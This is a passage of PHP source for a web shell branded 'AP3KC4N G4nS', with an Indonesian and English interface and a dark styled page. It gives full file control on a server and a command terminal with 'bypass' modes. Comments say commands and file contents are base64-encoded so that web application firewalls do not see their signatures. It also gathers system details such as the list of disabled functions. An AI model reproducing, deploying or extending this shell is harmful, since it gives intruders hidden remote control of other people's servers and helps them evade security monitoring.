        $up = ['name'=>$up['name'][$first],'tmp_name'=>$up['tmp_name'][$first],'error'=>$up['error'][$first],'size'=>$up['size'][$first]];
    }
    if(!$up || ($up['error'] ?? UPLOAD_ERR_NO_FILE) !== UPLOAD_ERR_OK){
        redir($current_dir,'error',($lang==='id'?'Upload gagal. Periksa ukuran file / batas upload server.':'Upload failed. Check file size / server upload limits.'),'&tab=unzip'.$lang_param);
    }
    $orig = basename((string)$up['name']);
    $uext = strtolower(pathinfo($orig, PATHINFO_EXTENSION));
    if($uext !== 'zip') redir($current_dir,'error',($lang==='id'?'Hanya file .zip yang didukung.':'Only .zip files are supported.'),'&tab=unzip'.$lang_param);
    if(!class_exists('ZipArchive')) redir($current_dir,'error',($lang==='id'?'ZipArchive tidak tersedia.':'ZipArchive not available.'),'&tab=unzip'.$lang_param);
    $saved = $current_dir.'/'.$orig;
    if(file_exists($saved)) $saved = $current_dir.'/'.pathinfo($orig,PATHINFO_FILENAME).'_'.date('Ymd_His').'.zip';
    if(!@move_uploaded_file($up['tmp_name'], $saved)) redir($current_dir,'error',($lang==='id'?'Gagal menyimpan file upload (permission folder?).':'Failed to save uploaded file (folder permission?).'),'&tab=unzip'.$lang_param);
    $zip = new ZipArchive();
    $res = $zip->open($saved);
    if($res !== TRUE){ @unlink($saved); redir($current_dir,'error',($lang==='id'?"Gagal membuka ZIP (kode: $res).":"Failed to open ZIP (code: $res)."),'&tab=unzip'.$lang_param); }
    // Tolak ZIP berisi path tidak aman (zip-slip)
    $unsafe = false;
    for($zi=0;$zi<$zip->numFiles;$zi++){
        $znm = str_replace('\\','/',(string)$zip->getNameIndex($zi));
        if($znm === '') continue;
        if(str_contains($znm,'..') || str_starts_with($znm,'/') || preg_match('#^[A-Za-z]:#',$znm)){ $unsafe = true; break; }
    }
    if($unsafe){ $zip->close(); @unlink($saved); redir($current_dir,'error',($lang==='id'?'ZIP ditolak: berisi path tidak aman.':'ZIP rejected: contains unsafe paths.'),'&tab=unzip'.$lang_param); }
    $zn = $zip->numFiles;
    if(($_POST['unzip_mode'] ?? 'auto') === 'here'){
        $dest = $current_dir;
    } else {
        $ubase = pathinfo($orig, PATHINFO_FILENAME);
        if($ubase === '') $ubase = 'extract_'.date('Ymd_His');
        $dest = $current_dir.'/'.$ubase;
        if(is_dir($dest)) $dest = $current_dir.'/'.$ubase.'_'.date('Ymd_His');
        @mkdir($dest, 0755, true);
    }
    if(!is_dir($dest)){ $zip->close(); @unlink($saved); redir($current_dir,'error',($lang==='id'?'Gagal membuat folder tujuan.':'Failed to create destination folder.'),'&tab=unzip'.$lang_param); }
    $uok = $zip->extractTo($dest);
    $zip->close();
    if(!$uok){ @unlink($saved); redir($current_dir,'error',($lang==='id'?'Ekstraksi gagal. Periksa permission folder tujuan.':'Extraction failed. Check destination folder permission.'),'&tab=unzip'.$lang_param); }
    $ukeep = isset($_POST['unzip_keep']);
    if(!$ukeep) @unlink($saved);
    $umsg = $lang==='id'
        ? "\"$orig\" berhasil diupload & diekstrak ($zn item) ke \"".basename($dest)."\".".($ukeep?' File ZIP disimpan.':'')
        : "\"$orig\" uploaded & extracted ($zn items) to \"".basename($dest)."\".".($ukeep?' ZIP file kept.':'');
    redir($current_dir,'success',$umsg,'&tab=unzip'.$lang_param);
}

// ── COPY FILE ──
if(isset($_POST['copy_file'])){
    $src = basename($_POST['copy_src'] ?? '');
    $dst = trim($_POST['copy_dest'] ?? '');
    $srcpath = realpath($current_dir.'/'.$src);
    if(!$dst) redir($current_dir,'error',($lang==='id'?"Tujuan tidak boleh kosong.":"Destination cannot be empty."),$tab_param.$lang_param);
    $dstpath = realpath($dst);
    if(!$dstpath || !is_dir($dstpath)) redir($current_dir,'error',($lang==='id'?"Folder tujuan tidak ditemukan.":"Destination folder not found."),$tab_param.$lang_param);
    if($srcpath && is_file($srcpath)){
        if(copy($srcpath, $dstpath.'/'.$src)) redir($current_dir,'success',($lang==='id'?"\"$src\" berhasil disalin.":"\"$src\" copied successfully."),$tab_param.$lang_param);
        else redir($current_dir,'error',($lang==='id'?"Gagal menyalin file.":"Failed to copy file."),$tab_param.$lang_param);
    }
}

// ── MOVE FILE ──
if(isset($_POST['move_file'])){
    $src = basename($_POST['move_src'] ?? '');
    $dst = trim($_POST['move_dest'] ?? '');
    $srcpath = realpath($current_dir.'/'.$src);
    if(!$dst) redir($current_dir,'error',($lang==='id'?"Tujuan tidak boleh kosong.":"Destination cannot be empty."),$tab_param.$lang_param);
    $dstpath = realpath($dst);
    if(!$dstpath || !is_dir($dstpath)) redir($current_dir,'error',($lang==='id'?"Folder tujuan tidak ditemukan.":"Destination folder not found."),$tab_param.$lang_param);
    if($srcpath && is_file($srcpath)){
        if(rename($srcpath, $dstpath.'/'.$src)) redir($current_dir,'success',($lang==='id'?"\"$src\" berhasil dipindah.":"\"$src\" moved successfully."),$tab_param.$lang_param);
        else redir($current_dir,'error',($lang==='id'?"Gagal memindahkan file.":"Failed to move file."),$tab_param.$lang_param);
    }
}

// ── DELETE FILE ──
if(isset($_GET['delete'])){
    $name=basename($_GET['delete']);
    $target=realpath($current_dir.'/'.$name);
    if($target&&is_file($target)&&unlink($target))
        redir($current_dir,'success',($lang==='id'?"File \"$name\" berhasil dihapus.":"File \"$name\" deleted successfully."),'&tab=files'.$lang_param);
    else
        redir($current_dir,'error',($lang==='id'?"Gagal menghapus \"$name\".":"Failed to delete \"$name\"."),'&tab=files'.$lang_param);
}

// ── DELETE FOLDER ──
if(isset($_GET['delete_dir'])){
    $name=basename($_GET['delete_dir']);
    $target=realpath($current_dir.'/'.$name);
    if($target&&is_dir($target)){
        function rmdir_recursive($dir){
            if(!is_dir($dir))return false;
            $items=scandir($dir);
            foreach($items as $item){
                if($item==='.'||$item==='..') continue;
                $path=$dir.'/'.$item;
                if(is_dir($path)) rmdir_recursive($path); else @unlink($path);
            }
            return @rmdir($dir);
        }
        if(rmdir_recursive($target))
            redir($current_dir,'success',($lang==='id'?"Folder \"$name\" berhasil dihapus.":"Folder \"$name\" deleted successfully."),'&tab=files'.$lang_param);
        else
            redir($current_dir,'error',($lang==='id'?"Gagal menghapus folder.":"Failed to delete folder."),'&tab=files'.$lang_param);
    } else redir($current_dir,'error',($lang==='id'?"Folder tidak ditemukan.":"Folder not found."),'&tab=files'.$lang_param);
}

// ── DOWNLOAD ──
if(isset($_GET['download'])){
    $target=realpath($current_dir.'/'.basename($_GET['download']));
    if($target&&is_file($target)){
        header('Content-Description: File Transfer');
        header('Content-Type: application/octet-stream');
        header('Content-Disposition: attachment; filename="'.basename($target).'"');
        header('Content-Length: '.filesize($target));
        readfile($target);exit;
    }
    redir($current_dir,'error',($lang==='id'?"File tidak ditemukan.":"File not found."),'&tab=files'.$lang_param);
}

// ── DOWNLOAD FOLDER AS ZIP ──
if(isset($_GET['download_dir'])){
    $name = basename($_GET['download_dir']);
    $target = realpath($current_dir.'/'.$name);
    if($target && is_dir($target) && class_exists('ZipArchive')){
        $tmpzip = sys_get_temp_dir().'/'.uniqid('dir_').$name.'.zip';
        $zip = new ZipArchive();
        if($zip->open($tmpzip, ZipArchive::CREATE) === TRUE){
            $files = new RecursiveIteratorIterator(new RecursiveDirectoryIterator($target), RecursiveIteratorIterator::LEAVES_ONLY);
            foreach($files as $file){
                if(!$file->isDir()){
                    $filePath = $file->getRealPath();
                    $relativePath = $name.'/'.substr($filePath, strlen($target)+1);
                    $zip->addFile($filePath, $relativePath);
                }
            }
            $zip->close();
            header('Content-Description: File Transfer');
            header('Content-Type: application/zip');
            header('Content-Disposition: attachment; filename="'.$name.'.zip"');
            header('Content-Length: '.filesize($tmpzip));
            readfile($tmpzip);
            @unlink($tmpzip);exit;
        }
    }
    redir($current_dir,'error',($lang==='id'?"Gagal membuat zip dari folder.":"Failed to create folder ZIP."),'&tab=files'.$lang_param);
}

// ── RENAME ──
if(isset($_POST['rename_file'])){
    $old=trim($_POST['old_name']??'');$new=trim($_POST['new_name']??'');
    if($new&&@rename($current_dir.'/'.$old,$current_dir.'/'.$new))
        redir($current_dir,'success',($lang==='id'?"\"$old\" → \"$new\" berhasil direname.":"\"$old\" → \"$new\" renamed successfully."),'&tab=files'.$lang_param);
    else
        redir($current_dir,'error',($lang==='id'?"Gagal rename \"$old\".":"Failed to rename \"$old\"."),'&tab=files'.$lang_param);
}

// ── UPLOAD ──
if(isset($_POST['upload'])){
    $success=0;$fail=0;
    if(isset($_FILES['files'])&&is_array($_FILES['files']['name'])){
        for($i=0;$i<count($_FILES['files']['name']);$i++){
            $fname=basename($_FILES['files']['name'][$i]);
            $target=$current_dir.'/'.$fname;
            if($fname&&move_uploaded_file($_FILES['files']['tmp_name'][$i],$target)) $success++; else $fail++;
        }
    }
    if($success>0&&$fail==0)
        redir($current_dir,'success',($lang==='id'?"$success file berhasil diupload.":"$success file(s) uploaded successfully."),'&tab=upload'.$lang_param);
    elseif($success>0)
        redir($current_dir,'success',($lang==='id'?"$success berhasil, $fail gagal.":"$success uploaded, $fail failed."),'&tab=upload'.$lang_param);
    else
        redir($current_dir,'error',($lang==='id'?"Gagal upload file.":"Failed to upload file."),'&tab=upload'.$lang_param);
}

// ── SAVE FILE ──
if(isset($_POST['save_file'])){
    $fname=$_POST['file_name']??'';
    $content = $_POST['file_content'] ?? '';
    // anti-WAF: isi file boleh dikirim base64 (fc_payload)
    if (!empty($_POST['fc_payload'])) $content = apc_payload_decode($_POST['fc_payload']);
    $bytes=file_put_contents($current_dir.'/'.$fname,$content);
    if($bytes!==false)
        redir($current_dir,'success',($lang==='id'?"\"$fname\" disimpan ($bytes bytes).":"\"$fname\" saved ($bytes bytes)."),"&tab=files&edit=".urlencode($fname).$lang_param);
    else
        redir($current_dir,'error',($lang==='id'?"Gagal menyimpan.":"Failed to save."),"&tab=files&edit=".urlencode($fname).$lang_param);
}

// ── CREATE FILE ──
if(isset($_POST['create_file'])){
    $fname=trim($_POST['new_file_name']??'');$path=$current_dir.'/'.$fname;
    if(!$fname) redir($current_dir,'error',($lang==='id'?"Nama tidak boleh kosong.":"Name cannot be empty."),'&tab=create'.$lang_param);
    elseif(file_exists($path)) redir($current_dir,'error',($lang==='id'?"File \"$fname\" sudah ada.":"File \"$fname\" already exists."),'&tab=create'.$lang_param);
    elseif(file_put_contents($path,'')!==false) redir($current_dir,'success',($lang==='id'?"File \"$fname\" berhasil dibuat.":"File \"$fname\" created successfully."),'&tab=create'.$lang_param);
    else redir($current_dir,'error',($lang==='id'?"Gagal membuat file.":"Failed to create file."),'&tab=create'.$lang_param);
}

// ── CREATE FOLDER ──
if(isset($_POST['create_folder'])){
    $fname=trim($_POST['new_folder_name']??'');$path=$current_dir.'/'.$fname;
    if(!$fname) redir($current_dir,'error',($lang==='id'?"Nama tidak boleh kosong.":"Name cannot be empty."),'&tab=create'.$lang_param);
    elseif(file_exists($path)) redir($current_dir,'error',($lang==='id'?"Folder \"$fname\" sudah ada.":"Folder \"$fname\" already exists."),'&tab=create'.$lang_param);
    elseif(@mkdir($path,0755,false)) redir($current_dir,'success',($lang==='id'?"Folder \"$fname\" berhasil dibuat.":"Folder \"$fname\" created successfully."),'&tab=create'.$lang_param);
    else redir($current_dir,'error',($lang==='id'?"Gagal membuat folder.":"Failed to create folder."),'&tab=create'.$lang_param);
}

// ── DUPLICATE FILE ──
if(isset($_GET['duplicate'])){
    $name=basename($_GET['duplicate']);$src=realpath($current_dir.'/'.$name);
    if($src&&is_file($src)){
        $pathinfo=pathinfo($name);
        $new_name=$pathinfo['filename'].'_copy.'.(isset($pathinfo['extension'])?$pathinfo['extension']:'');
        $new_path=$current_dir.'/'.$new_name;
        if(copy($src,$new_path))
            redir($current_dir,'success',($lang==='id'?"\"$name\" → \"$new_name\" berhasil diduplikasi.":"\"$name\" → \"$new_name\" duplicated."),'&tab=files'.$lang_param);
        else
            redir($current_dir,'error',($lang==='id'?"Gagal duplikasi.":"Failed to duplicate."),'&tab=files'.$lang_param);
    }
}

// ── CHANGE PERMISSIONS ──
if(isset($_POST['change_perms'])){
    $fname=$_POST['perm_file']??'';$perms=octdec($_POST['permissions']??'644');
    $path=$current_dir.'/'.$fname;
    if(file_exists($path)){
        if(@chmod($path,$perms))
            redir($current_dir,'success',($lang==='id'?"Permissions \"$fname\" → ".decoct($perms).".":"Permissions for \"$fname\" set to ".decoct($perms)."."),'&tab=files'.$lang_param);
        else
            redir($current_dir,'error',($lang==='id'?"Gagal ubah permissions.":"Failed to change permissions."),'&tab=files'.$lang_param);
    }
}

// ── EXECUTE COMMAND (multi-runner + bypass) ──
$cmd_output = '';
$cmd_input_val = '';
$cmd_runner = '';
$cmd_tried = '';
$cmd_code = null;
$cmd_mode = '';
if(isset($_POST['run_cmd']) || isset($_POST['run_bypass'])){
    // payload boleh ter-encode (b64: / z:) supaya signature command tidak kelihatan di body POST
    $raw = '';
    if (!empty($_POST['c_payload'])) $raw = apc_payload_decode($_POST['c_payload']);
    if ($raw === '' && isset($_POST['cmd_input'])) $raw = apc_payload_decode($_POST['cmd_input']);
    $cmd = trim((string)$raw);
    $cmd_input_val = $cmd;
    $cmd_mode = isset($_POST['run_bypass']) ? 'bypass' : 'auto';
    $cmd_ldso = trim((string)($_POST['ld_so'] ?? ''));
    if($cmd !== ''){
        $r = apc_run_cmd($cmd, $current_dir, $cmd_mode, $cmd_ldso);
        $cmd_runner = (string)$r['runner'];
        $cmd_tried  = implode(' → ', (array)$r['tried']);
        $cmd_code   = (int)$r['code'];
        if($r['ok']){
            $cmd_output = ((string)$r['output'] !== '') ? (string)$r['output'] : '[no output · exit ' . $cmd_code . ']';
        } else {
            $cmd_output = '[' . $r['error'] . ']';
        }
    }
    $active_tab = 'terminal';
}

// ── SEARCH FILES ──
$search_query='';
$search_results=[];
if(isset($_POST['search_files'])){
    $search_query=trim($_POST['search_query']??'');
    $active_tab = 'search';
    if($search_query){
        function search_recursive($dir,$pattern){
            $results=[];$items=@scandir($dir);
            if(!$items)return $results;
            foreach($items as $item){
                if($item==='.'||$item==='..') continue;
                $path=$dir.'/'.$item;
                if(stripos($item,$pattern)!==false)
                    $results[]=['name'=>$item,'path'=>$path,'is_dir'=>is_dir($path),'size'=>is_file($path)?filesize($path):0];
                if(is_dir($path)) $results=array_merge($results,search_recursive($path,$pattern));
            }
            return $results;
        }
        $search_results=search_recursive($current_dir,$search_query);
    }
}

// ── VIEW MODE ──
$view_mode = isset($_COOKIE['view_mode']) ? $_COOKIE['view_mode'] : 'list';
if(isset($_GET['view'])){
    $view_mode = $_GET['view'];
    setcookie('view_mode', $view_mode, time()+86400*30, '/');
}

// ── SORT ──
$sort_by  = isset($_GET['sort']) ? $_GET['sort'] : 'name';
$sort_dir = isset($_GET['sdir']) ? $_GET['sdir'] : 'asc';

// ── Edit file? ──
$edit_file = isset($_GET['edit']) ? $_GET['edit'] : null;
$edit_content = '';$edit_size = '';$edit_ext = '';$edit_mtime = '';
if($edit_file){
    $fp = $current_dir.'/'.$edit_file;
    if(is_file($fp)){
        $edit_content = file_get_contents($fp);
        $edit_size    = fmt_size(filesize($fp));
        $edit_ext     = strtolower(pathinfo($fp, PATHINFO_EXTENSION));
        $edit_mtime   = date('d M Y H:i', filemtime($fp));
        $active_tab   = 'files';
    } else { $edit_file = null; }
}

// ── Rename? ──
$rename_file = isset($_GET['rename']) ? $_GET['rename'] : null;

// ── Stats ──
$all_items = @scandir($current_dir) ?: [];
$all=array_filter($all_items,fn($f)=>$f!='.'&&$f!='..');
$fc_count=count(array_filter($all,fn($f)=>is_file($current_dir.'/'.$f)));
$dc_count=count(array_filter($all,fn($f)=>is_dir($current_dir.'/'.$f)));

$disk_free=function_exists('disk_free_space')?fmt_size(disk_free_space($current_dir)):'N/A';
$disk_total=function_exists('disk_total_space')?fmt_size(disk_total_space($current_dir)):'N/A';
$disk_used=function_exists('disk_free_space')&&function_exists('disk_total_space')?fmt_size(disk_total_space($current_dir)-disk_free_space($current_dir)):'N/A';

$eDir    = urlencode((string)$current_dir);
$eRoot   = urlencode((string)$root_dir);
$is_root = ($current_dir === $root_dir);
$parent_dir = dirname($current_dir);
$eParent = urlencode((string)$parent_dir);

$crumbs = breadcrumb_parts_full($current_dir, $root_dir);

function sort_link($col,$label,$icon,$current_sort,$current_dir_str,$current_sort_dir,$cur_tab='files',$lp=''){
    $nd=($current_sort===$col&&$current_sort_dir==='asc')?'desc':'asc';
    $arrow=($current_sort===$col)?($current_sort_dir==='asc'?' ↑':' ↓'):'';
    $eD=urlencode($current_dir_str);
    return "<a href='?dir={$eD}&sort={$col}&sdir={$nd}&tab=".urlencode($cur_tab)."$lp' style='color:var(--mute);text-decoration:none;font-size:.6rem;font-weight:700;text-transform:uppercase;letter-spacing:.16em'><i class='{$icon}'></i> {$label}{$arrow}</a>";
}

function listDirectory($dir,$sort_by='name',$sort_dir='asc',$view_mode='list',$active_tab='files',$t=[],$lp=''){
    $items=@scandir($dir);
    if(!$items){
        echo '<tr><td colspan="7" class="empty-td"><div class="empty-state"><i class="fa-solid fa-circle-exclamation"></i><span>'.htmlspecialchars($t['cannot_read']).'</span></div></td></tr>';
        return;
    }
    $dirs_arr=$files_arr=[];
    foreach($items as $f){
        if($f==='.'||$f==='..') continue;
        $fp=$dir.'/'.$f;
        $info=['name'=>$f,'mtime'=>@filemtime($fp),'perms'=>substr(sprintf('%o',@fileperms($fp)),-3),'size'=>is_file($fp)?@filesize($fp):0,'user'=>file_user($fp)];
        is_dir($fp)?$dirs_arr[]=$info:$files_arr[]=$info;
    }
    $cmp=function($a,$b)use($sort_by,$sort_dir){
        $v=match($sort_by){
            'size' =>$a['size']<=>$b['size'],
            'mtime'=>$a['mtime']<=>$b['mtime'],
            'perms'=>strcmp($a['perms'],$b['perms']),
            'user' =>strcasecmp($a['user'],$b['user']),
            default=>strcasecmp($a['name'],$b['name']),
        };
        return $sort_dir==='desc'?-$v:$v;
    };
    usort($dirs_arr,$cmp);
    usort($files_arr,$cmp);

    if(!$dirs_arr&&!$files_arr){
        echo '<tr><td colspan="7" class="empty-td"><div class="empty-state"><i class="fa-solid fa-box-open"></i><span>'.htmlspecialchars($t['empty_dir']).'</span></div></td></tr>';
        return;
    }

    $eD=urlencode($dir);

    // ── GRID VIEW ──
    if($view_mode==='grid'){
        echo '<tr><td colspan="7" style="padding:0"><div class="grid-view">';
        foreach($dirs_arr as $d){
            $eD2  = urlencode($dir.'/'.$d['name']);
            $eFH  = htmlspecialchars($d['name']);
            $eFU  = urlencode($d['name']);
            echo "<div class='grid-item' onclick=\"location='?dir={$eD2}&tab=files{$lp}'\">
              <div class='grid-icon'><i class='fa-solid fa-folder' style='color:#ffd700;font-size:2rem'></i></div>
              <div class='grid-name' title='{$eFH}'>{$eFH}</div>
              <div class='grid-meta'>DIR</div>
              <div class='grid-actions' onclick='event.stopPropagation()'>
                <a href='?dir={$eD2}&tab=files{$lp}' class='ab ab-open' title='{$t['open']}'><i class='fa-solid fa-folder-open'></i></a>
                <a href='?dir={$eD}&rename={$eFU}&tab=files{$lp}' class='ab ab-rename' title='{$t['rename']}'><i class='fa-solid fa-pen'></i></a>
                <a href='?dir={$eD}&download_dir={$eFU}{$lp}' class='ab ab-dl' title='{$t['dl_zip']}'><i class='fa-solid fa-file-zipper'></i></a>
                <a href='javascript:void(0)' class='ab ab-del' title='{$t['delete']}' onclick=\"confirmDelete('folder','{$eFH}','?dir={$eD}&delete_dir={$eFU}{$lp}')\"><i class='fa-solid fa-trash'></i></a>
              </div>
            </div>";
        }
        foreach($files_arr as $f){
            [$fic,$fcol] = fa_icon($f['name']);
            $eFH  = htmlspecialchars($f['name']);
            $eFU  = urlencode($f['name']);
            $sstr = fmt_size($f['size']);
            $isZip = in_array(strtolower(pathinfo($f['name'],PATHINFO_EXTENSION)),['zip','rar','tar','gz']);
            $extractBtn = $isZip ? "<a href='javascript:void(0)' class='ab ab-extract' title='{$t['extract']}' onclick=\"openExtractModal('{$eFH}');event.stopPropagation()\"><i class='fa-solid fa-box-archive'></i></a>" : "";
            echo "<div class='grid-item'>
              <div class='grid-icon'><i class='{$fic}' style='color:{$fcol};font-size:2rem'></i></div>
              <div class='grid-name' title='{$eFH}'>{$eFH}</div>
              <div class='grid-meta'>{$sstr}</div>
              <div class='grid-actions'>
                <a href='?dir={$eD}&edit={$eFU}&tab=files{$lp}' class='ab ab-edit' title='{$t['edit']}'><i class='fa-solid fa-code'></i></a>
                <a href='?dir={$eD}&rename={$eFU}&tab=files{$lp}' class='ab ab-rename' title='{$t['rename']}'><i class='fa-solid fa-pen'></i></a>
                <a href='?dir={$eD}&download={$eFU}{$lp}' class='ab ab-dl' title='{$t['download']}'><i class='fa-solid fa-download'></i></a>
                {$extractBtn}
                <a href='javascript:void(0)' class='ab ab-del' title='{$t['delete']}' onclick=\"confirmDelete('file','{$eFH}','?dir={$eD}&delete={$eFU}{$lp}')\"><i class='fa-solid fa-trash'></i></a>
              </div>
            </div>";
        }
        echo '</div></td></tr>';
        return;
    }

    // ── LIST VIEW ──
    foreach($dirs_arr as $d){
        $eD2  = urlencode($dir.'/'.$d['name']);
        $eFH  = htmlspecialchars($d['name']);
        $eFU  = urlencode($d['name']);
        $mtime= date('d M Y  H:i',$d['mtime']);
        echo "<tr class='fr selectable-row' data-name='{$eFH}' onclick=\"location='?dir={$eD2}&tab=files{$lp}'\" style='cursor:pointer'>
          <td class='cb-cell'><input type='checkbox' class='row-cb' value='{$eFH}' onclick='event.stopPropagation()'></td>
          <td class='nc'><span class='fi-wrap'><i class='fa-solid fa-folder fi-folder'></i></span><span class='fn'>{$eFH}</span></td>
          <td><span class='badge-dir'><i class='fa-solid fa-folder-open'></i> DIR</span></td>
          <td class='mtime'>{$mtime}</td>
          <td class='perms'>{$d['perms']}</td>
          <td class='fuser'><i class='fa-solid fa-user'></i>{$d['user']}</td>
          <td class='ac' onclick='event.stopPropagation()'>
            <a href='?dir={$eD2}&tab=files{$lp}' class='ab ab-open' title='{$t['open']}'><i class='fa-solid fa-folder-open'></i></a>
            <a href='?dir={$eD}&rename={$eFU}&tab=files{$lp}' class='ab ab-rename' title='{$t['rename']}'><i class='fa-solid fa-pen'></i></a>
            <a href='?dir={$eD}&download_dir={$eFU}{$lp}' class='ab ab-dl' title='{$t['dl_zip']}'><i class='fa-solid fa-file-zipper'></i></a>
            <a href='javascript:void(0)' class='ab ab-del' title='{$t['delete']}' onclick=\"confirmDelete('folder','{$eFH}','?dir={$eD}&delete_dir={$eFU}{$lp}')\"><i class='fa-solid fa-trash'></i></a>
          </td>
        </tr>";
    }

    foreach($files_arr as $f){
        $sstr = fmt_size($f['size']);
        [$fic,$fcol] = fa_icon($f['name']);
        $eFH  = htmlspecialchars($f['name']);
        $eFU  = urlencode($f['name']);
        $mtime= date('d M Y  H:i',$f['mtime']);
        $isZip = in_array(strtolower(pathinfo($f['name'],PATHINFO_EXTENSION)),['zip','rar','tar','gz']);
        $extractBtn = $isZip
            ? "<a href='javascript:void(0)' class='ab ab-extract' title='{$t['extract']}' onclick=\"openExtractModal('{$eFH}');return false\"><i class='fa-solid fa-box-archive'></i></a>"
            : "";
        echo "<tr class='fr selectable-row' data-name='{$eFH}'>
          <td class='cb-cell'><input type='checkbox' class='row-cb' value='{$eFH}' onclick='event.stopPropagation()'></td>
          <td class='nc'><span class='fi-wrap'><i class='{$fic} fi-file' style='color:{$fcol}'></i></span><span class='fn'>{$eFH}</span></td>
          <td><span class='fsize'>{$sstr}</span></td>
          <td class='mtime'>{$mtime}</td>
          <td class='perms'><a href='#' onclick=\"openPermModal('{$eFH}','{$f['perms']}');return false\" style='color:var(--mute);text-decoration:none'>{$f['perms']}</a></td>
          <td class='fuser'><i class='fa-solid fa-user'></i>{$f['user']}</td>
          <td class='ac'>
            <a href='?dir={$eD}&edit={$eFU}&tab=files{$lp}' class='ab ab-edit' title='{$t['edit']}'><i class='fa-solid fa-code'></i></a>
            <a href='?dir={$eD}&rename={$eFU}&tab=files{$lp}' class='ab ab-rename' title='{$t['rename']}'><i class='fa-solid fa-pen'></i></a>
            <a href='?dir={$eD}&duplicate={$eFU}{$lp}' class='ab ab-copy' title='{$t['duplicate']}'><i class='fa-solid fa-copy'></i></a>
            <a href='?dir={$eD}&download={$eFU}{$lp}' class='ab ab-dl' title='{$t['download']}'><i class='fa-solid fa-download'></i></a>
            <a href='javascript:void(0)' class='ab ab-zip' title='{$t['copymove']}' onclick=\"openCopyMoveModal('{$eFH}');return false\"><i class='fa-solid fa-arrows-up-down-left-right'></i></a>
            {$extractBtn}
            <a href='javascript:void(0)' class='ab ab-del' title='{$t['delete']}' onclick=\"confirmDelete('file','{$eFH}','?dir={$eD}&delete={$eFU}{$lp}')\"><i class='fa-solid fa-trash'></i></a>
          </td>
        </tr>";
    }
}

$lp = '&lang='.$lang;

$js_current_dir = addslashes($current_dir);
$js_root_dir    = addslashes($root_dir);

// ── SYSTEM INFO for Tools ──
function get_sys_info(){
    $info = [];
    $info['php_version']    = PHP_VERSION;
    $info['php_sapi']       = PHP_SAPI;
    $info['os']             = php_uname();
    $info['server_software']= $_SERVER['SERVER_SOFTWARE'] ?? 'N/A';
    $info['max_upload']     = ini_get('upload_max_filesize');
    $info['max_post']       = ini_get('post_max_size');
    $info['max_exec']       = ini_get('max_execution_time').'s';
    $info['memory_limit']   = ini_get('memory_limit');
    $info['extensions']     = implode(', ', get_loaded_extensions());
    $info['disabled_funcs'] = ini_get('disable_functions') ?: 'none';
    $info['session_save']   = ini_get('session.save_path') ?: 'default';
    $info['timezone']       = date_default_timezone_get();
    $info['curl']           = function_exists('curl_version') ? (curl_version()['version'] ?? 'yes') : 'N/A';
    $info['gd']             = function_exists('gd_info') ? (gd_info()['GD Version'] ?? 'yes') : 'N/A';
    $info['zip']            = class_exists('ZipArchive') ? 'Available' : 'Not available';
    $info['pdo']            = class_exists('PDO') ? implode(', ', PDO::getAvailableDrivers()) : 'N/A';
    $info['opcache']        = function_exists('opcache_get_status') ? 'Available' : 'N/A';
    return $info;
}
$sys_info = get_sys_info();
?>
<!DOCTYPE html>
<html lang="<?=$lang?>">
<head>
<meta charset="UTF-8">
<meta name="viewport" content="width=device-width,initial-scale=1">
<title><?=htmlspecialchars($t['title'])?> — AP3KC4N G4nS</title>
<link rel="icon" type="image/png" href="https://i.postimg.cc/NGb7rcJj/icon-itachi.png">
<link rel="preconnect" href="https://fonts.googleapis.com">
<link href="https://fonts.googleapis.com/css2?family=Fira+Code:wght@300;400;500;600;700&family=DM+Sans:ital,opsz,wght@0,9..40,300;0,9..40,400;0,9..40,500;0,9..40,600;0,9..40,700;1,9..40,300&display=swap" rel="stylesheet">
<link rel="stylesheet" href="https://cdnjs.cloudflare.com/ajax/libs/font-awesome/6.5.1/css/all.min.css">
<link rel="icon" type="image/svg+xml" href="<?=$itachi_favicon?>">
<style>
html{margin:0;padding:0;}
:root{
  --bg:#050506;--s1:#0d0a09;--s2:#150f0d;--s3:#1e1412;--s4:#2a1a16;
  --b1:#3a2018;--b2:#4d2a1e;--b3:#6b3a24;
  --v:#e6112c;--v2:#ff3d52;--v3:#ff8f9c;
  --c:#ffc42e;--c2:#ffe08a;
  --pk:#ff6a00;--pk2:#ffa64d;
  --y:#ffd700;--g:#ffcc33;--r:#ff2b3a;--o:#ff9f1a;
  --txt:#fff6ea;--dim:#e3c9a3;--mute:#b08a63;--ghost:#241611;
  --rad:14px;--rads:8px;--radp:5px;--tr:all .18s cubic-bezier(.4,0,.2,1);
}
*,*::before,*::after{box-sizing:border-box;margin:0;padding:0}
html{scroll-behavior:smooth}
body{background:var(--bg);color:var(--txt);font-family:'DM Sans',sans-serif;min-height:100vh;overflow-x:hidden;-webkit-font-smoothing:antialiased;margin:0;padding:0;}
.bg-layer{position:absolute;inset:0;pointer-events:none;z-index:0;}
.bg-layer::before{content:'';position:absolute;inset:0;background:radial-gradient(ellipse 90% 60% at 5% -10%,rgba(230,17,44,.18) 0%,transparent 55%),radial-gradient(ellipse 70% 80% at 100% 110%,rgba(255,196,46,.11) 0%,transparent 55%),radial-gradient(ellipse 60% 50% at 60% 55%,rgba(255,106,0,.07) 0%,transparent 55%);}
.bg-grid{position:absolute;inset:0;pointer-events:none;z-index:0;background-image:linear-gradient(rgba(230,17,44,.04) 1px,transparent 1px),linear-gradient(90deg,rgba(230,17,44,.04) 1px,transparent 1px);background-size:40px 40px;}
.wrap{position:relative;z-index:1;max-width:1380px;margin:0 auto;padding:20px 20px 100px;top:0;min-height:100vh;overflow:visible;border-radius:0;}
.hdr{display:flex;align-items:center;justify-content:space-between;margin:0 0 22px 0;padding-bottom:18px;border-bottom:1px solid var(--b1);flex-wrap:wrap;gap:12px;position:relative;z-index:2;}
.hdr::after{content:'';position:absolute;bottom:-1px;left:0;width:120px;height:1px;background:linear-gradient(90deg,var(--v),transparent);}
.brand-block{display:flex;align-items:center;gap:14px}
.brand-logo{width:44px;height:44px;border-radius:12px;background:linear-gradient(135deg,var(--v),var(--c));display:flex;align-items:center;justify-content:center;font-size:1.1rem;color:#fff;box-shadow:0 0 24px rgba(230,17,44,.5),0 0 48px rgba(230,17,44,.2);flex-shrink:0;}
.brand{font-family:'Fira Code',monospace;font-weight:700;font-size:clamp(1.1rem,3vw,1.6rem);letter-spacing:-.03em;background:linear-gradient(120deg,var(--v) 0%,var(--c) 50%,var(--pk) 100%);background-size:200% auto;-webkit-background-clip:text;-webkit-text-fill-color:transparent;animation:shimmer 5s linear infinite;line-height:1;}
@keyframes shimmer{to{background-position:200% center}}
.brand-sub{font-family:'Fira Code',monospace;font-size:.6rem;font-weight:300;color:var(--dim);letter-spacing:.2em;text-transform:uppercase;margin-top:2px;}
.hdr-right{display:flex;align-items:center;gap:8px;flex-wrap:wrap}
